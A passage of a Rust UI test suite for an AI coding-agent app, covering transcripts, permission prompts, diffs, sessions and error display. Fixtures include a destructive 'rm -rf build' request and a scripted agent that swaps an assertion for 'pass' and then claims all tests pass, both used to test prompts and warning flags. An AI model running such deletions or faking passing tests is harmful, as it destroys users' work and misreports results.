    // nothing under the message box switches it: a mark there had no name
    assert_eq!(result["under"], false);
    assert_eq!(result["before"], "false");
    assert_eq!(result["on"][0], "true");
    assert_eq!(result["on"][1], "on");
    assert_eq!(
        result["calls"],
        serde_json::json!([{ "on": true }, { "on": false }, { "on": true }])
    );
    assert_eq!(result["refused"][0], "false");
    assert!(
        result["refused"][1].as_str().unwrap().contains("Node.js"),
        "{}",
        result["refused"]
    );
    // a yes to searching the web was also a yes to a browser that did not exist yet
    assert_eq!(result["after"], "Ask");
}

#[test]
fn the_sessions_row_under_agents_keeps_its_name_whole_beside_a_long_model_name() {
    let Some(result) = page(
        r##"
        const select = document.getElementById("model");
        const option = document.createElement("option");
        option.value = option.textContent = "deepseek-v4.1-flash-fast";
        select.append(option);
        select.value = option.value;
        all.priced = true;
        all.dollars = 0;
        document.querySelector('.part[data-part="agents"]').click();
        showAgents();
        await tick();
        const row = document.querySelector("#agent-list li.own");
        const [who, model, cost] = [row.querySelector(".who"), row.querySelector(".state"), row.querySelector(".cost")];
        const at = (node) => node.getBoundingClientRect();
        // two boxes run into each other when each starts before the other ends, across and down
        const meet = (a, b) => at(a).left < at(b).right && at(b).left < at(a).right && at(a).top < at(b).bottom && at(b).top < at(a).bottom;
        return {
          said: [who.textContent, model.textContent, cost.textContent],
          // on one line the name was cut to what the model's name left it: 37 of its 70 pixels
          whole: who.scrollWidth <= who.clientWidth,
          meet: [meet(who, model), meet(who, cost), meet(model, cost)],
          inside: at(cost).right <= at(row).right + 1 && at(model).right <= at(row).right + 1,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["said"],
        serde_json::json!(["This session", "deepseek-v4.1-flash-fast", "$0.0000"])
    );
    assert_eq!(result["whole"], true);
    assert_eq!(result["meet"], serde_json::json!([false, false, false]));
    assert_eq!(result["inside"], true);
}

#[test]
fn a_long_line_of_code_or_a_long_name_does_not_make_the_window_scroll_sideways() {
    let Some(result) = page(
        r##"
        await begin("Show me");
        const long = "a_really_long_unbroken_name_that_has_no_spaces_in_it_and_keeps_going_and_going_and_going_and_going_and_going.rs";
        // said between two steps, with a block of code in it whose one line is wider than any window
        const text = "Like this:\n\n```rust\nfn " + long + long + "() {}\n```\n\n| file | lines |\n|---|---|\n| " + long + " | 12 |";
        emit("ibexx-event", { seq: 1, ts_ms: 1000, type: "model_response", text, tool_calls: [{ id: "c1", name: "read_file", args: { path: "src/a.rs" } }], usage: { input_tokens: 10, output_tokens: 1 } });
        for (let n = 0; n < 4; n++) await tick();
        const transcript = document.getElementById("transcript");
        const code = transcript.querySelector(".note pre");
        // the plan's goal names a file
        const goal = document.getElementById("plan-goal");
        goal.textContent = "Make " + long + " faster";
        goal.classList.remove("none");
        await tick();
        const panel = document.getElementById("panel");
        return {
          // by how much each can be moved sideways: what was to the right of the window was cut off
          chat: transcript.scrollWidth - transcript.clientWidth,
          panel: panel.scrollWidth - panel.clientWidth,
          code: !!code && code.scrollWidth > code.clientWidth && getComputedStyle(code).overflowX,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["chat"], 0);
    assert_eq!(result["panel"], 0);
    // the block of code is moved sideways by itself
    assert_eq!(result["code"], "auto");
}

#[test]
fn a_steps_time_follows_what_it_did_and_the_line_under_a_reply_says_tokens_sent_and_written() {
    let Some(result) = page(
        r##"
        await begin("run it");
        emit("ibexx-event", { seq: 1, ts_ms: 1000, type: "model_response", text: "", tool_calls: [{ id: "c1", name: "shell", args: { command: "npm test" } }, { id: "c2", name: "job_output", args: {} }], usage: { input_tokens: 44000, output_tokens: 1400 } });
        await tick();
        emit("ibexx-event", { seq: 2, ts_ms: 2000, type: "tool_result", call_id: "c1", tool: "shell", ok: true, output: "ok", ms: 25200 });
        emit("ibexx-event", { seq: 3, ts_ms: 2000, type: "tool_result", call_id: "c2", tool: "job_output", ok: true, output: "ok", ms: 15000 });
        await tick();
        const rows = [...document.querySelectorAll("#transcript .step")];
        const at = (node) => node.getBoundingClientRect();
        // from the end of a short command to its time: at the far edge of the row it was hundreds of
        // pixels, and a time could not be told from the one above it
        const gap = Math.round(at(rows[0].querySelector(".took")).left - at(rows[0].querySelector(".target")).right);
        const steps = rows.map((row) => [row.querySelector(".verb").textContent, row.querySelector(".took").textContent, Math.round(at(row).height)]);
        // the first reply began with its calls and was not timed. this one was written in 15 seconds
        emit("ibexx-event", { seq: 4, ts_ms: 3000, type: "model_response", text: "Done.", tool_calls: [], usage: { input_tokens: 47000, output_tokens: 1800 }, writing_ms: 15000 });
        emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null, unread: null });
        await tick();
        const line = document.querySelector("#transcript .tally");
        return { gap, steps, figures: [...line.querySelectorAll("b")].slice(1, 4).map((one) => one.textContent), words: line.textContent };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["gap"], 10);
    // "Job output" on one line: its row is as high as any other
    assert_eq!(
        result["steps"],
        serde_json::json!([["Shell", "25.2 s", 30], ["Job output", "15.0 s", 30]])
    );
    // sent, written, and written a second: the timed reply's 1,800 tokens in 15 seconds. the
    // untimed one's 1,400 are left out of the rate, not set against no time
    assert_eq!(result["figures"], serde_json::json!(["91k", "3k", "120"]));
    let words = result["words"].as_str().unwrap();
    assert!(
        words.contains("tokens") && words.contains("tokens/s") && !words.contains("tok "),
        "{words}"
    );
}

#[test]
fn how_fast_it_wrote_shows_only_when_a_reply_was_timed_and_comes_back_with_the_session() {
    let Some(result) = page(
        r##"
        const rate = () => [...document.querySelectorAll("#transcript .tally")].map((line) => line.textContent.includes("tokens/s") ? [...line.querySelectorAll("b")][3].textContent : null);
        // it reasoned out of sight before each reply, so neither was timed
        await begin("explain it");
        emit("ibexx-event", { seq: 1, ts_ms: 1000, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "read_file", args: { path: "a.rs" } }], usage: { input_tokens: 900, output_tokens: 800 } });
        emit("ibexx-event", { seq: 2, ts_ms: 1100, type: "tool_result", call_id: "c1", tool: "read_file", ok: true, output: "ok", ms: 30 });
        emit("ibexx-event", { seq: 3, ts_ms: 9000, type: "model_response", text: "It adds.", tool_calls: [], usage: { input_tokens: 1000, output_tokens: 2400 } });
        emit("ibexx-finished", { text: "It adds.", stop: "done", error: null, next: null, unread: null });
        await tick();
        const untimed = rate();
        // the same session opened again, a second reply timed in its record: 600 tokens in 4 seconds
        replies.sessions = [{ name: "s1", first: "explain it", last: null, ago: "now", current: false }];
        replies.open_session = { status: null, unread: null, flags: [], records: [
          { seq: 1, ts_ms: 1000, type: "session_start", task: "explain it", snapshot: null },
          { seq: 2, ts_ms: 9000, type: "model_response", text: "It adds.", tool_calls: [], usage: { input_tokens: 1000, output_tokens: 2400 } },
          { seq: 3, ts_ms: 9100, type: "session_end", reason: "done" },
          { seq: 4, ts_ms: 9500, type: "user_message", text: "and then?" },
          { seq: 5, ts_ms: 14000, type: "model_response", text: "Then it returns.", tool_calls: [], usage: { input_tokens: 1100, output_tokens: 600 }, writing_ms: 4000 },
          { seq: 6, ts_ms: 14100, type: "session_end", reason: "done" },
        ] };
        await showSessions();
        document.querySelector("#p-sessions li").click();
        for (let n = 0; n < 8; n++) await tick();
        return { untimed, reopened: rate() };
        "##,
    ) else {
        return;
    };
    // no number at all: 3,200 tokens over the whole wait would have read as a speed it never wrote at
    assert_eq!(result["untimed"], serde_json::json!([null]));
    assert_eq!(result["reopened"], serde_json::json!([null, "150"]));
}

#[test]
fn a_flag_the_engine_raises_is_a_yellow_line_under_the_reply_and_comes_back_with_the_session() {
    let Some(result) = page(
        r##"
        const order = () => [...document.querySelectorAll("#transcript .turn")].at(-1).querySelectorAll(".reply, .flag, .tally");
        const lines = () => [...document.querySelectorAll("#transcript .flag")].map((line) => line.textContent);
        await begin("fix it");
        emit("ibexx-event", { seq: 1, ts_ms: 1000, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "edit_file", args: { path: "tests/test_calc.py", old: "assert total == 3", new: "pass" } }], usage: { input_tokens: 100, output_tokens: 10 } });
        emit("ibexx-event", { seq: 2, ts_ms: 1100, type: "tool_result", call_id: "c1", tool: "edit_file", ok: true, output: "ok", ms: 30 });
        emit("ibexx-flag", { kind: "test_changed", text: "it removed an assertion in `tests/test_calc.py`." });
        // held until the turn ends: drawn at once it stood among the steps, above the reply
        const early = lines().length;
        emit("ibexx-event", { seq: 3, ts_ms: 1200, type: "model_response", text: "All tests pass.", tool_calls: [], usage: { input_tokens: 100, output_tokens: 10 } });
        emit("ibexx-flag", { kind: "unverified", text: "it says the tests pass, but none ran after its last change." });
        emit("ibexx-finished", { text: "All tests pass.", stop: "done", error: null, next: null, unread: null });
        await tick();
        const live = lines();
        const placed = [...order()].map((node) => node.className);
        const first = document.querySelector("#transcript .flag");
        const look = { color: getComputedStyle(first).color, code: first.querySelector("code")?.textContent };
        // the same session opened again, from its record
        replies.sessions = [{ name: "s1", first: "fix it", last: null, ago: "now", current: false }];
        replies.open_session = { status: null, unread: null, records: [
          { seq: 1, ts_ms: 1000, type: "session_start", task: "fix it", snapshot: null },
          { seq: 2, ts_ms: 1100, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "edit_file", args: { path: "tests/test_calc.py", old: "assert total == 3", new: "pass" } }], usage: { input_tokens: 100, output_tokens: 10 } },
          { seq: 3, ts_ms: 1200, type: "tool_result", call_id: "c1", tool: "edit_file", ok: true, output: "ok", ms: 30 },
          { seq: 4, ts_ms: 1300, type: "model_response", text: "All tests pass.", tool_calls: [], usage: { input_tokens: 100, output_tokens: 10 } },
          { seq: 5, ts_ms: 1400, type: "session_end", reason: "done" },
          { seq: 6, ts_ms: 1500, type: "user_message", text: "thanks" },
          { seq: 7, ts_ms: 1600, type: "model_response", text: "Glad to help.", tool_calls: [], usage: { input_tokens: 100, output_tokens: 10 } },
          { seq: 8, ts_ms: 1700, type: "session_end", reason: "done" },
        ], flags: [
          { at: 2, kind: "test_changed", text: "it removed an assertion in `tests/test_calc.py`." },
          { at: 3, kind: "unverified", text: "it says the tests pass, but none ran after its last change." },
        ] };
        await showSessions();
        document.querySelector("#p-sessions li").click();
        for (let n = 0; n < 8; n++) await tick();
        const turns = [...document.querySelectorAll("#transcript .turn")];
        const reopened = turns.map((one) => [...one.querySelectorAll(".flag")].length);
        return { early, live, placed, look, reopened, again: lines() };
        "##,
    ) else {
        return;
    };
    let said = serde_json::json!([
        "Check this: it removed an assertion in tests/test_calc.py.",
        "Check this: it says the tests pass, but none ran after its last change."
    ]);
    assert_eq!(result["early"], 0);
    assert_eq!(result["live"], said);
    assert_eq!(
        result["placed"],
        serde_json::json!(["reply", "flag", "flag", "tally"]),
        "the lines stand between the reply and the line of figures"
    );
    // the theme's yellow, and the path set as code
    assert_eq!(result["look"]["color"], "rgb(242, 201, 125)");
    assert_eq!(result["look"]["code"], "tests/test_calc.py");
    // under the reply of the turn that raised them, and not under the one after. each message
    // is two boxes: what was said, and the agent's turn
    assert_eq!(result["reopened"], serde_json::json!([0, 2, 0, 0]));
    assert_eq!(result["again"], said);
}

#[test]
fn a_climb_with_the_score_left_blank_is_judged_by_a_reviewer_and_shows_no_numbers() {
    let Some(result) = page(
        r##"
        const box = document.getElementById("message");
        const held = document.getElementById("climb-holdout");
        pickMode("Climb");
        box.value = "Make the README easier to follow";
        // a held-out check has no score to stand beside
        held.value = "python ../holdout.py";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        const refused = { said: document.getElementById("climb-problem").textContent, started: made("start_climb").length, at: document.activeElement.id };
        held.value = "";
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        const asked = made("start_climb")[0];
        const meta = document.querySelector("#transcript .climb-meta").textContent;
        // what the engine sends: a reviewer decided, and its figures only count the tries kept
        emit("ibexx-climb", { tab: 0, type: "start", judged: true, score: { value: 0, runs: [0], ms: 0 } });
        emit("ibexx-climb", { tab: 0, type: "attempt", attempt: 1, verdict: "kept", reason: "Closer to the task: the steps are numbered now", score: { value: 1, runs: [1], ms: 0 } });
        emit("ibexx-climb", { tab: 0, type: "attempt", attempt: 2, verdict: "rejected", reason: "No closer: it only moved a heading", score: { value: 1, runs: [1], ms: 0 } });
        await tick();
        const rows = [...document.querySelectorAll("#transcript .attempts li")].map((row) => [row.querySelector(".n").textContent, row.querySelector(".note").textContent, row.querySelector(".verdict").textContent, row.querySelector(".score").textContent]);
        return { refused, score: asked.score, meta, rows };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["refused"],
        serde_json::json!({"said": "A held-out check needs a command that prints the score.", "started": 0, "at": "climb-holdout"})
    );
    assert_eq!(result["score"], "");
    let meta = result["meta"].as_str().unwrap();
    assert!(meta.starts_with("judged by a reviewer"), "{meta}");
    // what became of each try and why, and no figure: a count of tries kept is not a score
    assert_eq!(
        result["rows"],
        serde_json::json!([
            ["start", "as the folder is now", "", ""],
            [
                "try 1",
                "Closer to the task: the steps are numbered now",
                "kept",
                ""
            ],
            [
                "try 2",
                "No closer: it only moved a heading",
                "not better",
                ""
            ]
        ])
    );
}

#[test]
fn a_pasted_screenshot_goes_with_the_message_and_can_be_taken_off_first() {
    let Some(result) = page(
        r##"
        const box = document.getElementById("message");
        const pixel = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC";
        const bytes = Uint8Array.from(atob(pixel), (c) => c.charCodeAt(0));
        const paste = (items) => {
          const data = new DataTransfer();
          for (const item of items) data.items.add(item);
          return box.dispatchEvent(new ClipboardEvent("paste", { clipboardData: data, bubbles: true, cancelable: true }));
        };
        // a picture is read off the clipboard in its own time: wait for it to show, not for a clock.
        // the page's clock is not the machine's here, and runs ahead of a read on a busy one: many
        // short waits give the read as many turns as a few long ones gave it, in a quarter of the
        // clock's time. on a loaded Mac the picture had not shown when 400 waits were over
        const pictures = () => document.querySelectorAll("#pasted .picture").length;
        const until = async (count) => {
          for (let n = 0; n < 2500 && pictures() !== count; n++) await new Promise((done) => setTimeout(done, 1));
        };
        // words pasted as words are left to the box
        const words = paste([]);
        paste([new File([bytes], "shot.png", { type: "image/png" })]);
        paste([new File([bytes], "other.png", { type: "image/png" })]);
        await until(2);
        const shown = document.querySelectorAll("#pasted .picture").length;
        // one is taken off again before it is sent
        document.querySelector("#pasted .picture button").click();
        await tick();
        const left = document.querySelectorAll("#pasted .picture").length;
        await begin("what is wrong here?");
        const sent = made("send")[0];
        // while it works, a picture waits for the next message and a note goes without it
        paste([new File([bytes], "later.png", { type: "image/png" })]);
        await until(1);
        box.value = "a note";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        return {
          words, shown, left,
          text: sent.text, pictures: sent.pictures, same: sent.pictures[0] === pixel,
          inTurn: document.querySelectorAll(".said-with img").length,
          note: made("note"),
          waiting: document.querySelectorAll("#pasted .picture").length,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["words"], true, "a paste of words was stopped");
    assert_eq!(result["shown"], 2);
    assert_eq!(result["left"], 1);
    assert_eq!(result["text"], "what is wrong here?");
    assert_eq!(result["pictures"].as_array().unwrap().len(), 1);
    assert_eq!(result["same"], true, "the picture did not arrive whole");
    assert_eq!(
        result["inTurn"], 1,
        "the message on screen shows what was sent with it"
    );
    assert_eq!(result["note"], serde_json::json!([{ "text": "a note" }]));
    assert_eq!(result["waiting"], 1);
}

#[test]
fn a_click_on_a_changed_file_shows_what_changed_in_it() {
    let Some(result) = page(
        r##"
        replies.file_diff = {
          path: "src/calc.txt", state: "changed", binary: false, added: 1, removed: 1,
          hunks: [{ before_start: 3, after_start: 3, lines: [
            { kind: "same", text: "def total(a, b):" },
            { kind: "removed", text: "    return a - b" },
            { kind: "added", text: "    return a + b" },
            { kind: "same", text: "" },
          ] }],
        };
        await begin("fix the sign");
        emit("ibexx-event", { type: "snapshot", id: "abcdef0123456789", label: "start" });
        emit("ibexx-event", { type: "model_response", text: null,
          tool_calls: [{ id: "c1", name: "edit_file", args: { path: "src/calc.txt", old: "a - b", new: "a + b" } }],
          usage: { input_tokens: 10, output_tokens: 5 } });
        emit("ibexx-event", { type: "tool_result", call_id: "c1", tool: "edit_file", ok: true, output: "ok", ms: 2 });
        await tick();
        const row = document.querySelector("#p-files li.file");
        const hidden = document.getElementById("diff").hidden;
        row.click();
        for (let n = 0; n < 4; n++) await tick();
        const lines = [...document.querySelectorAll("#diff-body .line")].map((line) => [line.className.replace("line ", ""), line.querySelector(".n").textContent, line.querySelector(".text").textContent]);
        const shown = {
          open: !document.getElementById("diff").hidden,
          path: document.getElementById("diff-path").textContent,
          count: document.getElementById("diff-count").textContent,
        };
        press(document.body, "Escape");
        await tick();
        return { hidden, asked: made("file_diff"), lines, shown, closed: document.getElementById("diff").hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["hidden"], true);
    assert_eq!(
        result["asked"],
        serde_json::json!([{ "workspace": "C:/work", "id": "abcdef0123456789", "path": "src/calc.txt" }])
    );
    assert_eq!(result["shown"]["open"], true);
    assert_eq!(result["shown"]["path"], "src/calc.txt");
    assert_eq!(result["shown"]["count"], "+1 \u{2212}1");
    assert_eq!(
        result["lines"],
        serde_json::json!([
            ["same", "3", "  def total(a, b):"],
            ["removed", "4", "\u{2212}     return a - b"],
            ["added", "4", "+     return a + b"],
            ["same", "5", "  "],
        ])
    );
    assert_eq!(result["closed"], true, "Esc goes back to the conversation");
}

#[test]
fn plan_first_sends_a_planning_turn_and_one_press_starts_the_work() {
    let Some(result) = page(
        r##"
        pickMode("Plan");
        await begin("rename the module");
        const planned = made("send")[0];
        emit("ibexx-status", { goal: "Rename the module", steps: [{ text: "Rename three files", state: "todo", ms: 0 }], behind: 0, finished: false });
        emit("ibexx-event", { type: "model_response", text: "I would rename three files.", tool_calls: [], usage: { input_tokens: 10, output_tokens: 5 } });
        emit("ibexx-finished", { text: "I would rename three files.", stop: "done", error: null, next: null, unread: null });
        await tick();
        const offered = document.querySelectorAll(".go-ahead").length;
        document.querySelector(".go-ahead").click();
        for (let n = 0; n < 6; n++) await tick();
        const go = made("send")[1];
        return {
          planned: planned.planFirst, offered,
          go: [go.text, go.planFirst],
          mode: document.getElementById("mode-name").textContent,
          left: document.querySelectorAll(".go-ahead").length,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["planned"], true);
    assert_eq!(result["offered"], 1);
    assert_eq!(
        result["go"],
        serde_json::json!(["Go ahead with the plan.", false])
    );
    assert_eq!(
        result["mode"], "Chat",
        "the work is not planned a second time"
    );
    assert_eq!(result["left"], 0, "the button is gone once it was used");
}

#[test]
fn a_late_list_of_sessions_from_the_folder_left_behind_is_not_shown() {
    let Some(result) = page(
        r##"
        let answer;
        replies.sessions = () => new Promise((done) => { answer = done; });
        const asked = showSessions();
        await tick();
        // the person picks another folder before the first one's list comes
        folder = "D:/other";
        answer([{ name: "old", first: "work in C:/work", last: null, ago: "1 h ago", current: false, ours: true }]);
        await asked;
        return [...document.querySelectorAll("#p-sessions li")].map((row) => row.textContent);
        "##,
    ) else {
        return;
    };
    assert!(!result.to_string().contains("work in C:/work"), "{result}");
}

#[test]
fn a_message_waits_while_an_earlier_session_is_being_opened() {
    let Some(result) = page(
        r##"
        replies.sessions = [
          { name: "mine", first: "my own work", last: null, ago: "1 h ago", current: false, ours: true },
        ];
        let opened;
        replies.open_session = () => new Promise((done) => { opened = done; });
        await showSessions();
        document.querySelector("#p-sessions li").click();
        await tick();
        // sent while the engine is still opening it, the message would run in the session being left
        const box = document.getElementById("message");
        box.value = "fix the tests";
        press(box, "Enter");
        for (let n = 0; n < 5; n++) await tick();
        const whileOpening = made("send").length;
        opened({ status: null, unread: null, records: [] });
        for (let n = 0; n < 4; n++) await tick();
        return { whileOpening, opened: made("open_session").length, kept: document.getElementById("message").value };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["opened"], 1, "{result}");
    assert_eq!(result["whileOpening"], 0, "a message went out mid-switch");
    assert_eq!(
        result["kept"], "fix the tests",
        "the words typed are not lost"
    );
}

#[test]
fn a_session_that_came_with_the_folder_is_marked_and_opens_on_a_second_press() {
    let Some(result) = page(
        r##"
        replies.sessions = [
          { name: "mine", first: "my own work", last: null, ago: "1 h ago", current: false, ours: true },
          { name: "theirs", first: "shipped with the project", last: null, ago: "just now", current: false, ours: false },
        ];
        replies.open_session = { status: null, unread: null, records: [] };
        await showSessions();
        const rows = [...document.querySelectorAll("#p-sessions li")];
        const marks = rows.map((row) => [row.classList.contains("came"), row.querySelector(".when").textContent]);
        rows[1].click();
        await tick();
        const afterOne = made("open_session").length;
        const told = rows[1].querySelector(".when").textContent;
        // the pointer leaves: the press is forgotten
        rows[1].dispatchEvent(new Event("mouseleave"));
        const forgotten = rows[1].querySelector(".when").textContent;
        rows[1].click();
        rows[1].click();
        for (let n = 0; n < 4; n++) await tick();
        return { marks, afterOne, told, forgotten, opened: made("open_session").map((call) => call.name) };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["marks"],
        serde_json::json!([[false, "1 h ago"], [true, "came with the folder"]])
    );
    assert_eq!(
        result["afterOne"], 0,
        "one press opened a conversation nobody here had"
    );
    assert_eq!(result["told"], "not yours: press again to open");
    assert_eq!(result["forgotten"], "came with the folder");
    assert_eq!(result["opened"], serde_json::json!(["theirs"]));
}

#[test]
fn a_question_under_an_open_diff_is_not_answered_by_the_keys_that_close_or_scroll_it() {
    let Some(result) = page(
        r##"
        replies.file_diff = { path: "a.txt", state: "changed", binary: false, added: 1, removed: 0,
          hunks: [{ before_start: 1, after_start: 1, lines: [{ kind: "added", text: "x" }] }] };
        await begin("run it");
        emit("ibexx-event", { type: "snapshot", id: "abc1234", label: "start", ts_ms: 1 });
        // the person clicked somewhere in the window: the keyboard is not in the message box
        document.activeElement.blur();
        emit("ibexx-ask", { id: 1, tool: "shell", effect: "irreversible", detail: "rm -rf build", forever: null });
        await settle();
        // the person looks at a changed file before answering: the diff now covers the question
        await showDiff("a.txt");
        const covered = !document.getElementById("diff").hidden;
        const target = document.activeElement || document.body;
        press(target, "Escape");
        await tick();
        const afterEsc = { answers: made("answer").length, diffOpen: !document.getElementById("diff").hidden };
        // again, and this time the keys that would allow
        await showDiff("a.txt");
        press(document.body, "1");
        press(document.body, "2");
        document.querySelector(".ask button").click();
        await tick();
        const afterKeys = made("answer").length;
        // with the diff closed the question takes its keys again
        press(document.body, "Escape");
        await tick();
        press(document.body, "Escape");
        await tick();
        const closed = { diffOpen: !document.getElementById("diff").hidden, answers: made("answer") };
        // a question that arrives while a diff is open is not left hidden
        await showDiff("a.txt");
        emit("ibexx-ask", { id: 2, tool: "shell", effect: "irreversible", detail: "ls", forever: null });
        await tick();
        return { covered, afterEsc, afterKeys, closed, hiddenAfterAsk: document.getElementById("diff").hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["covered"], true);
    assert_eq!(
        result["afterEsc"],
        serde_json::json!({"answers": 0, "diffOpen": false}),
        "Esc on an open diff closes the diff, and answers nothing"
    );
    assert_eq!(
        result["afterKeys"], 0,
        "a question that cannot be seen was answered"
    );
    assert_eq!(result["closed"]["diffOpen"], false);
    assert_eq!(result["closed"]["answers"].as_array().unwrap().len(), 1);
    assert_eq!(result["closed"]["answers"][0]["allow"], false);
    assert_eq!(
        result["hiddenAfterAsk"], true,
        "a new question was left under the diff"
    );
}

#[test]
fn feedback_in_the_bottom_bar_opens_githubs_form_with_the_version_and_system_and_nothing_else() {
    let Some(result) = page_after(
        r#"window.__TAURI__.app = { getVersion: async () => "0.9.7" };"#,
        r##"
        await tick();
        const button = document.getElementById("feedback");
        const box = (node) => node.getBoundingClientRect();
        const bar = button.closest(".frame.bottom");
        const state = document.getElementById("state");
        button.click();
        await tick();
        const asked = calls.filter((call) => call.command === "open_link").map((call) => call.args.url);
        const page = new URL(asked[0]);
        return {
          inBar: !!bar, before: !!(button.compareDocumentPosition(state) & Node.DOCUMENT_POSITION_FOLLOWING),
          apart: Math.round(box(state).left - box(button).right), words: button.textContent,
          opened: asked.length, at: page.origin + page.pathname, asks: [...page.searchParams.keys()],
          template: page.searchParams.get("template"), version: page.searchParams.get("version"),
          system: ["Windows", "macOS", "Linux"].includes(page.searchParams.get("system")),
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["inBar"], true);
    assert_eq!(
        result["before"], true,
        "it stands before the state, at the right"
    );
    // set apart, or "Feedback Ready" read as one phrase
    assert!(result["apart"].as_i64().unwrap() >= 20, "{result}");
    assert_eq!(result["words"], "Feedback");
    assert_eq!(result["opened"], 1);
    assert_eq!(result["at"], "https://github.com/aykk/ibexx/issues/new");
    // the form, the version and the system: no folder, session or model of the person's
    assert_eq!(
        result["asks"],
        serde_json::json!(["template", "version", "system"])
    );
    assert_eq!(result["template"], "feedback.yml");
    assert_eq!(result["version"], "0.9.7");
    assert_eq!(result["system"], true);
}

#[test]
fn the_feedback_form_has_the_fields_the_app_fills_in() {
    // a field the app fills in by its id must be in the form, or GitHub drops what was filled in
    let form = fs::read_to_string(
        Path::new(env!("CARGO_MANIFEST_DIR")).join(".github/ISSUE_TEMPLATE/feedback.yml"),
    )
    .unwrap();
    for id in ["what", "version", "system"] {
        assert!(form.contains(&format!("id: {id}\n")), "no field {id}");
    }
    let app =
        fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("app/ui/app.js")).unwrap();
    assert!(app.contains(r#"searchParams.set("template", "feedback.yml")"#));
}

#[test]
fn a_providers_error_is_shown_as_its_message_not_its_json() {
    let Some(result) = page(
        r##"
        const said = [];
        for (const error of [
          'Anthropic returned HTTP 401: {"type":"error","error":{"type":"authentication_error","message":"invalid x-api-key"}}',
          'model endpoint returned HTTP 400: {"detail":"model not found"}',
          'model endpoint returned HTTP 502: <html>bad gateway</html>',
          'Anthropic returned HTTP 400: {"type":"error"}',
        ]) {
          await begin("hello");
          emit("ibexx-finished", { text: null, stop: "done", next: null, unread: null, error });
          await tick();
          said.push([...document.querySelectorAll("#transcript .problem")].at(-1).textContent);
          document.getElementById("setup").hidden = true;
        }
        return said;
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result,
        serde_json::json!([
            "Anthropic returned HTTP 401: invalid x-api-key",
            "model endpoint returned HTTP 400: model not found",
            // no JSON, or none with a message: shown as it came
            "model endpoint returned HTTP 502: <html>bad gateway</html>",
            "Anthropic returned HTTP 400: {\"type\":\"error\"}"
        ])
    );
}

#[test]
fn a_key_the_provider_refuses_brings_back_the_step_that_connects_one() {
    let Some(result) = page(
        r##"
        await begin("hello");
        emit("ibexx-finished", { text: null, stop: "done", next: null, unread: null,
          error: 'Anthropic returned HTTP 401: {"type":"error","error":{"type":"authentication_error","message":"invalid x-api-key"}}' });
        await tick();
        const card = document.getElementById("setup");
        const shown = !card.hidden;
        const title = document.getElementById("setup-title").textContent;
        const button = document.getElementById("setup-next").textContent;
        // a key the provider refuses again says so, and the step stays
        replies.connect = () => { throw "the provider refused the key"; };
        document.getElementById("setup-key").value = "sk-new";
        document.getElementById("setup-next").click();
        for (let n = 0; n < 6; n++) await tick();
        const stillShown = !card.hidden;
        const said = document.getElementById("setup-said").textContent;
        // one it takes closes the step
        replies.connect = () => [["claude-opus-5-5", "Opus 5.5"]];
        document.getElementById("setup-key").value = "sk-good";
        document.getElementById("setup-next").click();
        for (let n = 0; n < 8; n++) await tick();
        return { shown, title, button, stillShown, said, closed: card.hidden, keys: made("connect").map((call) => call.key) };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["shown"], true,
        "a refused key left no way to enter another"
    );
    assert_eq!(result["title"], "Connect a model");
    assert_eq!(result["button"], "Done");
    assert_eq!(result["stillShown"], true);
    assert_eq!(result["said"], "the provider refused the key");
    assert_eq!(result["closed"], true);
    assert_eq!(result["keys"], serde_json::json!(["sk-new", "sk-good"]));
}

#[test]
fn the_view_stays_where_the_person_scrolled_while_the_agent_writes() {
    let Some(result) = page(
        r##"
        await begin("write a lot");
        const lines = Array.from({ length: 200 }, (_, n) => "line " + n).join("\n");
        emit("ibexx-text", lines);
        await frame();
        const transcript = document.getElementById("transcript");
        const tall = transcript.scrollHeight > transcript.clientHeight + 200;
        const atBottom = transcript.scrollHeight - transcript.scrollTop - transcript.clientHeight < 40;
        // the person scrolls up to read
        transcript.scrollTop = 0;
        transcript.dispatchEvent(new Event("scroll"));
        emit("ibexx-text", "\nmore\nand more");
        await frame();
        const held = transcript.scrollTop;
        // back at the bottom, it follows again
        transcript.scrollTop = transcript.scrollHeight;
        transcript.dispatchEvent(new Event("scroll"));
        emit("ibexx-text", "\n" + lines);
        await frame();
        const follows = transcript.scrollHeight - transcript.scrollTop - transcript.clientHeight < 40;
        return { tall, atBottom, held, follows };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["tall"], true,
        "the test needs a transcript taller than its window"
    );
    assert_eq!(result["atBottom"], true);
    assert_eq!(
        result["held"], 0,
        "the view jumped back to the bottom while the person read"
    );
    assert_eq!(result["follows"], true);
}

#[test]
fn two_presses_of_start_the_work_start_it_once_and_enter_mid_composition_sends_nothing() {
    let Some(result) = page(
        r##"
        // a letter being composed (Korean, Japanese, Chinese input): its Enter picks the letter
        const box = document.getElementById("message");
        box.value = "안녕";
        press(box, "Enter", { isComposing: true });
        press(box, "Process", { keyCode: 229 });
        for (let n = 0; n < 5; n++) await tick();
        const composing = made("send").length;
        box.value = "";

        pickMode("Plan");
        await begin("rename the module");
        emit("ibexx-status", { goal: "Rename", steps: [{ text: "Rename three files", state: "todo", ms: 0 }], behind: 0, finished: false });
        emit("ibexx-finished", { text: "A plan.", stop: "done", error: null, next: null, unread: null });
        await tick();
        // the engine answers about the key a moment late, and the button is pressed twice
        let release;
        replies.connected = () => new Promise((done) => { release = () => done(true); });
